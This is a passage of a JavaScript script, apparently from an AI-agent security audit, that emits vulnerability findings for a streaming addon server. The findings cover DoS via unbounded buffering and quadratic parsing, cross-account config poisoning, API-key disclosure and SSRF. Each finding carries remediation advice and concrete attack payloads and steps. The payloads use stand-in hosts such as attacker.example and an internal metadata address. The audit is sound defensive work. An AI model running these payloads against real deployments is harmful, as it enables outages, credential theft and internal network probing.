// Task 285 r22 — security-audit run-1 Phase 4: findings.json emitter.
// Records consolidated from 6 hunter agents + 1 adversarial verifier agent.
'use strict';
const fs = require('fs');
const OUT = '/home/z/my-project/security-audit-skill/ignatiusphoenix/run-1/findings.json';

const T = (arr) => arr.map(([kind, file, line, scope, description]) => ({ kind, file, line, scope, description }));
const E = (arr) => arr.map(([file, line, description]) => ({ file, line, description }));
const C = (arr) => arr.map(([kind, description]) => ({ kind, description }));

const COND_KIND = {
  precondition: 'system_configuration',
  environment: 'environmental_dependency',
  interaction: 'user_interaction',
  third_party: 'third_party_dependency',
  network: 'network_routing',
  data: 'data_state',
  timing: 'timing_dependency'
};
const asArr = (v) => Array.isArray(v) ? v : [v];

function confirmed(f) {
  return {
    verdict: 'confirmed',
    fingerprint: f.fp.replace(/\|/g, ':'),
    title: f.title,
    description: f.desc,
    root_cause: f.root,
    intended_behavior: f.intended,
    trace: T(f.trace),
    evidence: E(f.evidence),
    conditions: C(f.conditions.map(([k, d]) => [COND_KIND[k] || 'system_configuration', d])),
    execution: {
      attacker_perspective: f.persp,
      payloads: asArr(f.payloads),
      instructions: asArr(f.instructions),
      observed_result: f.observed
    },
    remediation: {
      strategy: f.fix
    },
    severity: {
      likelihood: { score: f.likelihood, reason: f.likelihood_reason },
      impact: { score: f.impact, reason: f.impact_reason },
      overall_severity: f.overall || f.impact
    },
    confidence: { score: f.confidence || 'high', reason: f.confidence_reason || 'Full source path re-verified by an independent verifier agent; decisive local checks where reproducible offline.' }
  };
}
function needsValidation(f) {
  return {
    verdict: 'needs_validation',
    fingerprint: f.fp.replace(/\|/g, ':'),
    title: f.title,
    description: f.desc,
    claimed_root_cause: f.root,
    trace: T(f.trace),
    evidence: E(f.evidence),
    blockers: asArr(f.blocker),
    validation_plan: { local: f.planLocal || 'No local step required — the mechanism is source-verified and the shipped fix is behavior-neutral.', deployment: f.plan || f.blocker }
  };
}

const records = [];

// ───────────────────────── CONFIRMED ─────────────────────────
records.push(confirmed({
  fp: 'unbounded-buffer|src/utils/Fetcher.js@371-391|fetcher-upstream-buffer-uncapped',
  title: 'Unbounded upstream response buffering in Fetcher.fetchWithTimeout — one anonymous request can OOM the 512MB instance',
  desc: 'The shared transport used by /proxy (stellar buffered rung), /subfix rung-1, /subtitle-file downloads and all ~67 scraper fetches accumulates the entire upstream body (success and >=400 paths) with no byte cap. The only timeout is a socket-INACTIVITY timer, so slow-drip bodies are unbounded in both bytes and wall clock. bounded-read.cjs (12MB counting destroyer) exists but is wired only at proxy/got call sites, never into Fetcher.',
  root: 'res.on("data", c => chunks.push(c)) with no byte counter before Buffer.concat (Fetcher.js:371-392; 4xx path :362-368 discards the body unbounded).',
  intended: 'Every server-side upstream read is byte-capped at the transport, matching the 12MB PROXY_BUFFER_CAP doctrine the rest of the codebase already enforces.',
  trace: [
    ['entrypoint', 'src/index.js', 1541, "app.get('/proxy')", 'anonymous GET /proxy?url=<attacker>&origin=https://stellar.gdn (origin param is attacker-minted; isStellarPayload needs nothing else)'],
    ['propagation', 'src/index.js', 1721, 'buffered branch', 'm3u8-shaped attacker path enters the buffered relay branch'],
    ['propagation', 'src/index.js', 1818, 'stellar rung', 'fetcher.fetchWithTimeout(null, targetUrl, {rawBuffer:true}) — bypasses boundedGotBuffer'],
    ['propagation', 'src/index.js', 1937, 'buffered branch', 'the 12MB refusal runs only AFTER full accumulation — bounds the serve, not the read'],
    ['propagation', 'src/utils/subSanitize.cjs', 184, 'fetchClean rung 1', '/subfix first transport is the same uncapped Fetcher path'],
    ['propagation', 'src/utils/subtitleProviders.js', 456, 'fget', '/subtitle-file + verify probes use rawBuffer fetchWithTimeout, also uncapped'],
    ['sink', 'src/utils/Fetcher.js', 373, 'fetchWithTimeout', 'chunks.push per chunk, no cap; Buffer.concat at :390 — peak memory = full body (utf8 mode 2-3x); shared sink for every path above']
  ],
  evidence: [
    ['src/utils/Fetcher.js', 371, 'success path accumulates every chunk with no cap'],
    ['src/utils/Fetcher.js', 364, '4xx path also accumulates unbounded, body then discarded'],
    ['src/utils/bounded-read.cjs', 29, 'the 12MB counting-destroyer exists but is only used by got-scraping call sites'],
    ['src/index.js', 1937, 'post-hoc 12MB check fires after peak memory is already spent'],
    ['src/utils/Fetcher.js', 403, 'timeout option is a socket-inactivity timer — slow-drip never trips it']
  ],
  conditions: [
    ['precondition', 'attacker-controlled public http(s) URL (their own hosting)'],
    ['precondition', 'no rate tier on /proxy, /subfix, /extract, /subtitles, /subtitle-file'],
    ['environment', 'Render free tier 512MB single instance']
  ],
  persp: 'An anonymous curl client points any relay endpoint at a large or slow-drip body on their own host and repeats concurrently.',
  payloads: 'GET /proxy?url=https://attacker.example/big.m3u8&origin=https%3A%2F%2Fstellar.gdn&forceHls=1 ; GET /subfix?url=https://attacker.example/sub ; GET /subtitle-file/<ref pointing at attacker-served large file on an allowlisted host>',
  instructions: 'Serve a multi-GB (or slow-drip) body from a public host and issue the relay requests concurrently; observe RSS via /health memoryMB until the process is OOM-killed.',
  observed: 'Offline: chunk-accumulation lines verified in source; bounded-read cap confirmed absent from this transport; verifier measured no local memory proof (no-network rule) — mechanism is source-certain, memory result is the documented OOM class.',
  fix: 'Give Fetcher.fetchWithTimeout a counting-destroyer body cap (12MB, matching bounded-read.cjs PROXY_BUFFER_CAP) applied to success and 4xx accumulation in both utf8 and rawBuffer modes; on exceed destroy the request and reject with a labeled error.',
  likelihood: 'high', likelihood_reason: 'One anonymous HTTP GET with no preconditions triggers the path; trivially repeated.',
  impact: 'high', impact_reason: 'OOM kill of the single shared process = full addon outage + 502 wake windows for all users.',
  units: ['src/index.js#/proxy + /range-proxy — Resource and file handling']
}));

records.push(confirmed({
  fp: 'unbounded-map|src/utils/configSync.cjs@227-255|configsync-bootstrap-seed-unbounded-store',
  title: 'Anonymous bootstrap seeding bypasses the store caps (MAX_ENTRIES/MAX_CONFIG_BYTES) — a few anonymous GETs inflate the heap by MBs each and wedge the event loop with sync whole-store writes',
  desc: 'seedFromBootstrap (the unauthenticated /<segment>/manifest.json self-heal path) skips both bounds that setConfig enforces. decodeSegment inflates z-segments with zlib.inflateRawSync without maxOutputLength, so an ~11KB URL segment yields an 8MB config object (measured: accepted where setConfig rejects the identical object; RSS +78MB per entry). 1,100 distinct sync_ids all persisted (LRU bypass measured). The lastWriteAt map is never evicted either, and every seed schedules a synchronous JSON.stringify-of-the-whole-store + writeFileSync flush.',
  root: 'seedFromBootstrap sets entries directly without the MAX_CONFIG_BYTES check and MAX_ENTRIES LRU eviction that setConfig enforces; decodeSegment inflates without an output cap.',
  intended: 'The bootstrap self-heal writes are bounded by exactly the same per-entry size and entry-count caps as every other store write, and the z-inflate has a maxOutputLength.',
  trace: [
    ['entrypoint', 'src/index.js', 504, 'segmentConfigMiddleware', 'regex accepts /<any-segment>/manifest.json — anonymous, untiered'],
    ['propagation', 'src/utils/addonConfig.cjs', 133, 'decodeSegment', 'zlib.inflateRawSync without maxOutputLength — ~11KB URL inflates to an 8MB object'],
    ['propagation', 'src/index.js', 666, 'bootstrap branch', 'configSync.seedFromBootstrap(syncId, raw) on store miss'],
    ['propagation', 'src/utils/configSync.cjs', 82, 'schedulePersist', 'synchronous stringify of the whole store + writeFileSync on the event loop'],
    ['propagation', 'src/utils/configSync.cjs', 177, 'lastWriteAt.set', 'second unbounded map — set on every seed/write, never evicted'],
    ['sink', 'src/utils/configSync.cjs', 251, 'seedFromBootstrap', 'entries.set with no MAX_CONFIG_BYTES / MAX_ENTRIES check (verifier measured 1101 entries retained)']
  ],
  evidence: [
    ['src/utils/configSync.cjs', 132, 'setConfig enforces 64KB + 1000-entry LRU — the exact bounds the seed path skips'],
    ['src/utils/addonConfig.cjs', 135, 'inflateRawSync without maxOutputLength'],
    ['src/index.js', 666, 'unauthenticated seed call site'],
    ['src/utils/configSync.cjs', 147, 'lastWriteAt.set without eviction']
  ],
  conditions: [
    ['precondition', 'none beyond network access — each seed is one anonymous GET'],
    ['environment', '512MB single-process tier']
  ],
  persp: 'An anonymous client loops GET /<segment>/manifest.json with a distinct z-segment sync_id per request.',
  payloads: 'GET /z<deflate(config JSON with sync_id=s1)>.manifest.json, then s2, s3, ... (each ~11KB URL)',
  instructions: 'Repeat with distinct sync_ids; watch /health memoryMB and event-loop latency (any other endpoint\u2019s TTFB).',
  observed: 'Verifier local measurement: 10,939-char segment → decodeSegment 20ms → seed accepted an 8MB entry (setConfig rejects it: "config too large"); RSS delta 78MB; 1,100 distinct sids all retained.',
  fix: 'In seedFromBootstrap: reject configs over MAX_CONFIG_BYTES (return null — install still works via bootstrap passthrough) and apply the same MAX_ENTRIES oldest-entry eviction as setConfig; add maxOutputLength (e.g. 1MB) to the decodeSegment inflate with a try/catch; evict lastWriteAt in the same eviction branches.',
  likelihood: 'high', likelihood_reason: 'Single anonymous requests, no preconditions, trivially scripted.',
  impact: 'high', impact_reason: 'OOM kill / multi-second event-loop stalls for every user of the single shared process.',
  units: ['configSync maps + module-level caches — Resource accumulation']
}));

records.push(confirmed({
  fp: 'cross-account-verified-store-write|src/index.js@5341-5393|version-sid-verified-poison',
  title: 'POST /api/config/:sid grants verified:true to ANY account — a self-minted verified write poisons another user\u2019s config-version store entry and defeats the Task-242 heal',
  desc: 'The route verifies auth_uuid+auth_password (proving any account, e.g. the attacker\u2019s own free account) but never binds that identity to the sid\u2019s owner. The entry lands with verified:true and a fresh updatedAt; the version-install heal trusts verified entries on freshness alone, so the poison is served to the victim\u2019s players until their next own save. /api/install-hints/:uuid (anonymous, 30/min) enumerates the victim\u2019s version ids, weakening the precondition from "knows the shared sid" to "knows the uuid that rides every install URL".',
  root: 'verifyUserGetConfigAndHash(authUuid, authPassword) success grants verified:true with no comparison of authUuid to the sid owner (owner map noteVersionSidOwner/getVersionSidOwner exists but is not consulted at this route).',
  intended: 'A verified store write for a version sid must be bound to that version\u2019s owner account; writes by any other identity are rejected or stored unverified so the Task-242 re-align can heal them.',
  trace: [
    ['entrypoint', 'src/index.js', 5341, 'POST /api/config/:sid', 'attacker POSTs their OWN auth_uuid+auth_password under the victim\u2019s version sid (anonymous-reachable; version ids enumerable via the install-hints twin)'],
    ['propagation', 'src/index.js', 5247, '/api/install-hints/:uuid', 'anonymous enumeration of the victim\u2019s version ids — weakens the precondition from shared sid to shared uuid'],
    ['propagation', 'src/index.js', 5373, 'verification block', 'verifyUserGetConfigAndHash proves the attacker\u2019s account — no owner comparison anywhere'],
    ['propagation', 'src/index.js', 984, 'versionInstallMiddleware', 'verified entries trusted on freshness alone → re-align to the library embed is SKIPPED'],
    ['propagation', 'src/index.js', 5389, 'setConfig', 'entry stored verified:true, updatedAt=now'],
    ['sink', 'src/index.js', 1344, '/stream route', 'store snapshot replaces the whole config served to the victim\u2019s players']
  ],
  evidence: [
    ['src/index.js', 5373, 'auth verified against any account; sid owner never checked'],
    ['src/index.js', 984, 'storeUsable = existing.updatedAt >= accountEntry.updatedAt for verified entries (freshness only)'],
    ['src/utils/configSync.cjs', 146, 'entry has no owner field'],
    ['src/index.js', 5247, 'install-hints enumerates version ids without auth (only a 30/min tier)']
  ],
  conditions: [
    ['precondition', 'attacker knows the victim\u2019s uuid or a shared version sid'],
    ['precondition', 'attacker holds any real account (POST /api/user is anonymous)'],
    ['environment', 'curl-style client passes sameOriginApiGuard (Origin-less)']
  ],
  persp: 'Attacker mints a free account, resolves the victim\u2019s version sid via install-hints or a shared URL, and POSTs attacker-chosen config bytes with their own credentials.',
  payloads: 'POST /api/config/v<victim-version-sid> {"auth_uuid":"<attacker uuid>","auth_password":"<attacker pw>","config":{...74 sources on...}}',
  instructions: 'After the POST, request the victim\u2019s /stremio/<uuid>-<version>/manifest.json and observe the attacker\u2019s source set served; re-POST after each victim save to re-stick.',
  observed: 'Offline replica of the exact heal gate (index.js:978-998 expressions, dummy entries): cross-account verified poison {verified:true, updatedAt:now} vs accountEntry.updatedAt=now-7d → storeUsable=TRUE (heal skipped) — matches source.',
  fix: 'At POST /api/config/:sid: when the sid is a version sid with a known owner (userStore.getVersionSidOwner), require authUuid === ownerUuid (403 otherwise); stamp every verified entry with the verifying uuid (extend configSync.setConfig with an owner field); in the version-install heal, treat a verified entry as owner-owned only when its recorded owner matches the URL\u2019s uuid.',
  likelihood: 'medium', likelihood_reason: 'Requires the victim\u2019s uuid/sid (public share artifacts) plus one free account; no auth bypass of the password itself.',
  impact: 'high', impact_reason: 'Persistent cross-tenant configuration overwrite — full control of what the victim\u2019s addon serves; defeats an explicit security control (the Task-242 heal).',
  units: ['accountTier routes — Access control']
}));

records.push(confirmed({
  fp: 'sync-bcrypt-unthrottled|src/utils/userStore.cjs@531-558|config-sid-auth-bcrypt-eventloop-dos',
  title: 'Synchronous bcrypt(10) compare on the untiered POST /api/config/:sid — cheap anonymous event-loop monopolization and an unthrottled online password oracle',
  desc: 'verifyUserGetConfigAndHash\u2019s compact fallback runs bcrypt.compareSync on every attempt; the route carrying it has no rate tier (unlike the account family\u2019s 30/min). Mirror-at-birth accounts (both a compact bcrypt row and a v2 row) guarantee the fallback runs on any wrong password. The repo\u2019s own comment prices the compare at 60-100ms on a fast core and 1-2s on Render\u2019s 0.1-CPU tier.',
  root: 'bcrypt.compareSync on the verify fallback path (userStore.cjs:534/:552/:1025) combined with the missing rate tier on /api/config/:sid.',
  intended: 'Password verification is either async (event-loop-friendly) or only reachable through the tiered account routes; every unauthenticated oracle route carries a rate tier.',
  trace: [
    ['entrypoint', 'src/index.js', 5341, 'POST /api/config/:sid', 'anonymous, untiered, JSON body'],
    ['propagation', 'src/index.js', 5373, 'auth block', 'auth_uuid+auth_password present → userStore.verifyUserGetConfigAndHash'],
    ['propagation', 'src/utils/userStore.cjs', 531, 'verifyUserGetConfigAndHash', 'v2 verify fails fast → compact fallback'],
    ['sink', 'src/utils/userStore.cjs', 534, 'verifyUserGetConfigAndHash', 'bcrypt.compareSync — full synchronous bcrypt(10) on the shared event loop']
  ],
  evidence: [
    ['src/utils/userStore.cjs', 807, 'createUserAccount mirrors both rows — the attacker\u2019s own account qualifies immediately'],
    ['src/utils/userStore.cjs', 987, 'repo\u2019s own cost note: 1-2 seconds per compare on the 0.1-CPU tier'],
    ['src/index.js', 1110, 'tiers exist for the account family but not this route']
  ],
  conditions: [
    ['precondition', 'one free account (POST /api/user, tiered 10/min — a single call)'],
    ['precondition', 'curl-style client (no Origin header) passes sameOriginApiGuard']
  ],
  persp: 'Attacker loops wrong-password POSTs against their own uuid (or any known uuid) to pin the event loop.',
  payloads: 'POST /api/config/x {"auth_uuid":"<own uuid>","auth_password":"wrong","config":{}} at ~15 req/s',
  instructions: 'Measure any other endpoint\u2019s TTFB while the loop runs — login/stream/health requests stall behind each synchronous compare.',
  observed: 'Local: bcryptjs compareSync(10) best-of-3 = 70-71ms on a dev core (prod multiplier per the repo\u2019s own userStore.cjs:987 comment).',
  fix: 'Convert the compact-fallback compare to await bcrypt.compare (async) in verifyUserGetContextAndHash\u2019s callers, and add per-client+global mkTier to POST/GET /api/config/:sid.',
  likelihood: 'high', likelihood_reason: 'Self-serve account + no tier; trivially scripted.',
  impact: 'high', impact_reason: 'Global latency collapse (event loop pinned) for a single shared 0.1-CPU instance — same class the r21 anti-502 work just eliminated.',
  units: ['accountTier routes — Access control']
}));

records.push(confirmed({
  fp: 'sid-churn-no-rate-tier|src/index.js@5341-5405|config-sid-unthrottled',
  title: 'POST/GET /api/config/:sid carry no rate tier — anonymous churn evicts other users\u2019 live store entries (global LRU) and probes sid existence',
  desc: 'Every other mutating /api route carries a tier; these two do not. configSync\u2019s MAX_ENTRIES=1000 eviction is global FIFO — anonymous writes past 1000 entries evict real users\u2019 device/version entries, degrading their installs to bootstrap until the next page save. GET answers 404 vs 200 per sid (existence oracle).',
  root: 'Missing mkTier middleware on both route registrations.',
  intended: 'The route family carries the same per-client+global tiers as the rest of the /api surface.',
  trace: [
    ['entrypoint', 'src/index.js', 5341, 'POST /api/config/:sid', 'no tier middleware (contrast every other mutating /api route)'],
    ['propagation', 'src/index.js', 5395, 'GET /api/config/:sid', 'twin route equally untiered — 404/200 sid existence oracle'],
    ['propagation', 'src/utils/configSync.cjs', 147, 'lastWriteAt.set', 'second unbounded map, never evicted'],
    ['sink', 'src/utils/configSync.cjs', 135, 'setConfig eviction', 'oldest-entry eviction is global — anonymous churn evicts other users\u2019 entries']
  ],
  evidence: [
    ['src/index.js', 1116, 'tier inventory — /api/config/:sid absent'],
    ['src/utils/configSync.cjs', 139, 'blind oldest-entry eviction']
  ],
  conditions: [['precondition', 'sustained scripted writes (4-48 char sids, 64KB cap each)']],
  persp: 'Anonymous script POSTs distinct sids at wire rate.',
  payloads: 'POST /api/config/aaa1 {"config":{}} /aaa2 /aaa3 ...',
  instructions: 'Sustained loop; observe other installs re-seeding from bootstrap (store entries disappearing).',
  observed: 'Source-verified route registrations; verifier grep of every mkTier wiring confirms absence.',
  fix: 'Wrap both handlers with per-client+global mkTier (suggest 30/min per client + 240/min global on POST, 60+600 on GET).',
  likelihood: 'high', likelihood_reason: 'No preconditions.',
  impact: 'medium', impact_reason: 'Integrity/availability harm to other users\u2019 stored entries; bounded memory.',
  units: ['accountTier routes — Access control']
}));

records.push(confirmed({
  fp: 'config-sid-get-secret-disclosure|src/index.js@5395-5405|sid-holder-reads-api-keys',
  title: 'GET /api/config/:sid returns the full config verbatim — inherited subtitle-provider API keys disclosed to any sid holder',
  desc: 'Version store entries inherit the account\u2019s four API key values (subsource/subdl/wyzie/jimaku) via withInheritedSubtitleSettings; the GET returns the whole entry to anyone holding the sid (enumerable from a uuid via install-hints). The codebase\u2019s own doctrine elsewhere echoes key COUNT, never values.',
  root: 'res.json({ ok, sid, config }) without field redaction.',
  intended: 'The capability sid authorizes "serve this install\u2019s streams", not "export secret values"; key-bearing reads require the account password (POST /api/config/load/:userUUID).',
  trace: [
    ['entrypoint', 'src/index.js', 5395, 'GET /api/config/:sid', 'anonymous'],
    ['propagation', 'src/utils/subtitleInherit.cjs', 26, 'SUBTITLE_SYNC_FIELDS', 'the four *_api_key fields ride every store-write path'],
    ['sink', 'src/index.js', 5404, 'route response', 'config echoed verbatim including key values']
  ],
  evidence: [
    ['src/utils/subtitleInherit.cjs', 26, 'key fields in the inherited set'],
    ['src/index.js', 4555, 'the codebase\u2019s own count-only doctrine for key echoes'],
    ['public/configure.js', 4770, 'dashboard version-activation consumes key VALUES from this GET (paired client change required)']
  ],
  conditions: [['precondition', 'sid known/learned (shared install URL, history/referer leak, or install-hints enumeration)']],
  persp: 'Anyone holding a shared install URL reads the victim\u2019s paid provider keys.',
  payloads: 'GET /api/config/v<victim-version-sid>',
  instructions: 'Read config.subsource_api_key etc. from the JSON response.',
  observed: 'Offline replica: withInheritedSubtitleSettings({sources}, {subsource_api_key:"sk_live_DUMMY_123", jimaku_api_key:"jk_dummy_456"}) → both values present in the returned entry.',
  fix: 'Redact the four *_api_key fields (recursive strip) in the GET response; restore the dashboard\u2019s key inputs from the password-verified account-load path instead of the store GET.',
  likelihood: 'medium', likelihood_reason: 'Requires sid possession/enumeration.',
  impact: 'medium', impact_reason: 'Third-party paid credential disclosure (quota theft), not server credentials.',
  units: ['accountTier routes — Access control']
}));

records.push(confirmed({
  fp: 'resource-dual-ref-recursion|src/utils/subtitleProviders.js@1631-1643|nested-dual-ref-exponential-fanout',
  title: 'Forged nested "dual" subtitle refs fan out materialization exponentially per anonymous request (2^depth fetch jobs; no depth cap, no rate tier)',
  desc: 'materializeTrack\u2019s dual branch recurses into ref.a/ref.b with no depth counter; the deadline check is vacuous for each node\u2019s first pair and each level re-arms its own deadline; distinct leaf URLs defeat fileInflight dedupe. Measured: depth-6 → 64 leaf fetches; depth-4 with alts → 1,296. The 12s route race returns to the client but the job tree keeps running.',
  root: 'Unbounded recursion on attacker-minted ref structure in the dual branch.',
  intended: 'Dual pairs are exactly one level deep; refs are server-minted, so any nested-dual input is invalid and refused.',
  trace: [
    ['entrypoint', 'src/index.js', 3926, '/subtitle-file/:ref', 'attacker-minted base64url JSON ref; only top-level p validated; untiered'],
    ['propagation', 'src/utils/subtitleProviders.js', 1631, 'materializeTrack dual branch', 'pairs from ref.a/ref.b/alts — children are raw attacker JSON'],
    ['sink', 'src/utils/subtitleProviders.js', 1640, 'Promise.all recursion', 'exponential job creation; each leaf is a real allowlisted-host fetch through the uncapped Fetcher path']
  ],
  evidence: [
    ['src/utils/subtitleProviders.js', 1639, 'deadline check vacuous for the first pair (attempted empty)'],
    ['src/utils/subtitleProviders.js', 1619, 'dedupe keyed on full ref encoding — distinct u defeats it'],
    ['src/index.js', 3926, 'route registered with no rate tier']
  ],
  conditions: [['precondition', 'none beyond network access — one GET suffices']],
  persp: 'Anonymous client sends one ~7KB GET with a 25-30-deep nested dual ref.',
  payloads: 'GET /subtitle-file/<base64url of {"p":"dual","a":{"p":"dual","a":{...}},...}>',
  instructions: 'One request; observe outbound fetch count/sockets and RSS via /health.',
  observed: 'Verifier arithmetic + hunter stub-fetcher measurement: depth-6 nested dual → 64 fetch calls from one materializeTrack call.',
  fix: 'Reject dual refs whose a/b are themselves duals (single level only), or thread a depth parameter capped at 1-2; add per-client+global mkTier to /subtitle-file and /subtitles; cap fileInflight.',
  likelihood: 'high', likelihood_reason: 'One anonymous request, no preconditions.',
  impact: 'medium', impact_reason: 'Exhaustion of heap/sockets plus abuse of allowlisted third parties; compounds with the Fetcher cap finding.',
  units: ['/subtitles + /subtitle-file — Feature abuse and data leakage']
}));

records.push(confirmed({
  fp: 'superlinear-parse|src/utils/formatter.cjs@748-793|formatter-template-quadratic-parse-dos',
  title: 'Quadratic parseTemplate failure path + untiered synchronous preview route — one anonymous request costs up to ~2s of event-loop-exclusive CPU; saved templates replay it per card on /stream',
  desc: 'Every unmatched "{" in a template triggers an O(n) closing-probe + slice + regex + paren-match, then advances one char — Θ(n²) on "}"-free or late-"}" templates. Measured 121.7ms per 20k-char parse; a max-shape preview request (8 samples × 2 templates) costs ~1.9s of uninterrupted sync CPU. The route has no rate tier, and saved 20k templates re-parse per card on every /stream round for that account.',
  root: 'parseTemplate\u2019s unmatched-brace path performs O(n) work per character with no bail; formatStream re-parses both templates on every call with no memoization.',
  intended: 'Template parsing is linear-bounded regardless of input shape, and the anonymous preview route carries a rate tier.',
  trace: [
    ['entrypoint', 'src/index.js', 5468, 'POST /api/formatter-preview', 'anonymous, untiered, 20k-char templates accepted'],
    ['propagation', 'src/index.js', 5519, 'preview loop', 'formatStream per sample — 16 full parses per request, no cache'],
    ['propagation', 'src/utils/StreamResolver.js', 2420, 'per-card build', 'saved templates re-parse per card on /stream (no parse cache)'],
    ['sink', 'src/utils/formatter.cjs', 777, 'parseTemplate unmatched-brace path', 'indexOf("}")+slice+regex+match per unmatched "{" — Θ(n²) on the shared event loop']
  ],
  evidence: [
    ['src/utils/formatter.cjs', 788, 'advance-one-char loop with per-iteration O(n) probe'],
    ['src/index.js', 5468, 'route registered without mkTier'],
    ['src/utils/addonConfig.cjs', 303, 'saved templates capped at exactly the worst-case 20000 chars']
  ],
  conditions: [
    ['precondition', 'preview: none beyond network access'],
    ['precondition', 'stream surface: one free account saving an evil template once']
  ],
  persp: 'Anonymous curl loops max-shape preview bodies; or a free account saves one 20k "}"-free template.',
  payloads: 'POST /api/formatter-preview {"name":"{".repeat(20000),"description":"{".repeat(20000),"samples":[...8...]}',
  instructions: 'Measure other endpoints\u2019 TTFB while looping the request; or save the template and request /stream.',
  observed: 'Local measurements: 8.9/7.1/21.4/79.4/121.7 ms at 2k/4k/8k/16k/20k chars (quadratic from 8k); 8 samples × 2 templates = 1.94s one event-loop turn.',
  fix: 'Bound the closing-probe window in parseTemplate (e.g. 2048-char bounded probe; spans beyond it are literal text) and cap parsed template length at 4096 chars (legit templates are <1KB); add per-client+global mkTier to /api/formatter-preview.',
  likelihood: 'high', likelihood_reason: 'No preconditions for the preview surface.',
  impact: 'high', impact_reason: 'Event-loop-exclusive seconds per request on the single shared 0.1-CPU process.',
  units: ['/api/formatter-preview — Injection']
}));

records.push(confirmed({
  fp: 'ssrf-extract-chain|src/extractor/SuperVideo.js@39-93|extract-entry-no-egress-guard',
  title: '/extract has no egress validation at entry (the only relay route without it) and keyword-host extractors fetch attacker-derived URLs with no policy',
  desc: 'Every other relay (/proxy, /range-proxy, /subfix, /debug/rawfetch) validates the entry URL; /extract does not. Extractor supports() predicates substring-match attacker-registrable domains (supervideo.evil.com passes), attacker pages derive arbitrary playlist URLs, and one extractor even raw-fetches the derived URL with plain undici fetch — bypassing Fetcher entirely. Result: request-forgery to internal space with a reachability/port oracle, internal 302 Location read-back via the returned card URL, and an open redirector on the deployment domain.',
  root: 'Missing entry validation on /extract + missing entry-hop privacy check in Fetcher.fetchWithTimeout (redirect hops only) + one unguarded raw fetch sink in SuperVideo.extractInternal.',
  intended: 'The egress policy (isPublicHttpUrl + redirect-hop checks) holds at the /extract entry and on every server-side fetch, exactly as it does on the other relays.',
  trace: [
    ['entrypoint', 'src/index.js', 1481, '/extract', 'no isPublicHttpUrl/assertPublicDns on the url param (contrast /proxy 1578-1583)'],
    ['propagation', 'src/extractor/SuperVideo.js', 40, 'supports()', 'substring keyword match admits attacker domains'],
    ['propagation', 'src/extractor/SuperVideo.js', 50, 'extractInternal', 'fetcher.text(ctx, url) — Fetcher has no entry-host check'],
    ['propagation', 'src/utils/embed.js', 15, 'derive', 'attacker page yields arbitrary https URL (verified locally with the repo\u2019s own unpacker)'],
    ['sink', 'src/extractor/SuperVideo.js', 70, 'probe fetch', 'raw undici fetch(playlistUrl, {redirect:"follow"}) — no egress control of any kind']
  ],
  evidence: [
    ['src/index.js', 1481, 'entry lacks the guard every sibling relay has'],
    ['src/utils/Fetcher.js', 141, 'no entry-host check in fetchWithTimeout (redirect hops only :193/:217)'],
    ['src/extractor/SuperVideo.js', 70, 'raw fetch sink outside Fetcher']
  ],
  conditions: [
    ['precondition', 'attacker registers a domain containing an extractor keyword and controls its DNS/page'],
    ['environment', 'read-back limited to 4KB head sniff + status/Location oracles (no full body relay)']
  ],
  persp: 'Anonymous curl GET /extract?url=https://supervideo.evil.com/x&index=0.',
  payloads: 'GET /extract?url=https://supervideo.evil.com/packed.html&index=0 where the packed payload names http://169.254.169.254/ or an internal host.',
  instructions: 'Differentiate 503 (reachable, probe lacks #EXTM3U) vs 302-to-internal-Location (unreachable) for port/reachability enumeration; the 302 Location also leaks internal redirect targets.',
  observed: 'Local (no network): supports("supervideo.evil.com")=true; repo unpacker turned an attacker-shaped packed page into https://m.internal.attacker.example:8443/hls/index.m3u8; isPublicHttpUrl(derived)=true.',
  fix: 'Add isPublicHttpUrl validation to the /extract entry; add an entry-hop isPublicHttpUrl check inside Fetcher.fetchWithTimeout (systemic — covers every extractor fetch); guard or reroute SuperVideo\u2019s raw fetch through the guarded Fetcher; add per-hop checks to Fetcher.getFinalRedirectUrl.',
  likelihood: 'medium', likelihood_reason: 'Requires attacker-registered keyword domains; request-forgery and oracle only.',
  impact: 'medium', impact_reason: 'Server-side request forgery to internal space with limited read-back; breaks the codebase\u2019s own egress invariant.',
  units: ['/extract + /subfix + /debug/rawfetch — Injection', 'egress-guard — Chained vulnerabilities']
}));

records.push(confirmed({
  fp: 'ssrf-redirect-resolver|src/utils/Fetcher.js@75-82|getfinalredirect-no-egress-per-hop',
  title: 'Fetcher.getFinalRedirectUrl follows Location hops with zero egress checks — the per-hop guards exist only in fetchWithTimeout',
  desc: 'The manual redirect resolver (used by the Fsst extractor family) recurses into attacker-chosen Location values without isPrivateHost/assertPublicDns — the exact checks fetchWithTimeout\u2019s redirect handling performs. An internal service\u2019s 302 Location is returned as the card URL and shipped to the attacker.',
  root: 'getFinalRedirectUrl predates the Task 253/265 per-hop fixes and never received them.',
  intended: 'Every redirect hop in the shared transport passes the same privacy checks.',
  trace: [
    ['entrypoint', 'src/index.js', 1481, '/extract', 'attacker keyword domain reaches the Fsst extractor'],
    ['propagation', 'src/extractor/Fsst.js', 36, 'extractInternal', 'fetcher.getFinalRedirectUrl(ctx, attackerUrl)'],
    ['sink', 'src/utils/Fetcher.js', 78, 'getFinalRedirectUrl', 'recurses into Location with no privacy check; result shipped back to the caller']
  ],
  evidence: [
    ['src/utils/Fetcher.js', 77, 'HEAD maxRedirects:0 loop, no policy'],
    ['src/utils/Fetcher.js', 193, 'the equivalent check that exists in fetchWithTimeout'],
    ['src/extractor/Fsst.js', 33, 'fileHref taken verbatim from the attacker page, http allowed']
  ],
  conditions: [['precondition', 'attacker-controlled "fsst" keyword domain; maxCount bounds hops per call but each hop is attacker-chosen']],
  persp: 'Anonymous /extract call drives HEAD requests to internal space.',
  payloads: 'GET /extract?url=https://fsst.evil.com/f.html&index=0 with the page naming an internal http URL that 302s.',
  instructions: 'Observe the returned card URL — an internal Location value is direct read-back.',
  observed: 'Source-verified unguarded recursion; fetch behavior not exercised (no-network rule).',
  fix: 'Mirror fetchWithTimeout\u2019s redirect handling in getFinalRedirectUrl (isPrivateHost + assertPublicDns per hop before recursing).',
  likelihood: 'medium', likelihood_reason: 'Keyword-domain registration + internal hop required.',
  impact: 'medium', impact_reason: 'Internal header read-back channel; same invariant break as the /extract finding.',
  units: ['/extract + /subfix + /debug/rawfetch — Injection']
}));

records.push(confirmed({
  fp: 'response-ct-reflection-xss|src/index.js@2293-2297|proxy-upstream-content-type-xss',
  title: '/proxy and /range-proxy relay upstream Content-Type verbatim — attacker HTML executes on the deployment origin (no CSP on these paths)',
